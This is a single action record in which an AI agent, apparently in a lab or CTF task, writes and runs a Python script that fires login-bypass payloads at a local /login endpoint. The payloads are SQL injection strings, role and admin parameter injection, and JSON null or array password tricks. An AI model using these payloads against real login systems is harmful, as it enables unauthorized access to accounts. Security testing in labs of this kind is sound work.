# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"修复引号后跑登录绕过载荷测试","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/bypass.py \u003c\u003c'EOF'\nimport socket, re\n\ndef recv_all(s, wait=1.0):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\ndef login_raw(body, ct):\n    pkt = f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nContent-Type: {ct}\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\".encode()\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    s.sendall(pkt)\n    d = recv_all(s)\n    s.close()\n    return d\n\npayloads = [\n    (\"username=admin' --\u0026password=x\", \"application/x-www-form-urlencoded\"),\n    (\"username=admin' OR '1'='1\u0026password=x\", \"application/x-www-form-urlencoded\"),\n    (\"username=admin\u0026password=test\u0026admin=1\u0026role=admin\", \"application/x-www-form-urlencoded\"),\n    ('{\"username\":\"admin\",\"password\":\"test\"}', \"application/json\"),\n    ('{\"username\":\"admin\",\"password\":null}', \"application/json\"),\n    ('{\"username\":\"admin\",\"password\":[\"test\",\"test\"]}', \"application/json\"),\n    ('{\"username\":\"admin\",\"role\":\"admin\",\"password\":\"x\"}', \"application/json\"),\n]\nfor body, ct in payloads:\n    d = login_raw(body, ct)\n    head = d.split(b\"\\r\\n\")[0]\n    m = re.search(rb'error-message\"\u003e([^\u003c]*)\u003c', d)\n    st = \"302-REDIRECT\" if b\"302\" in head else (m.group(1).decode() if m else \"other\")\n    print(f\"{body[:45]!r} ct={ct[:12]} -\u003e {st}\")\nEOF\npython3 /tmp/bypass.py"},"identifier":"bypass_payloads_v2"}
```

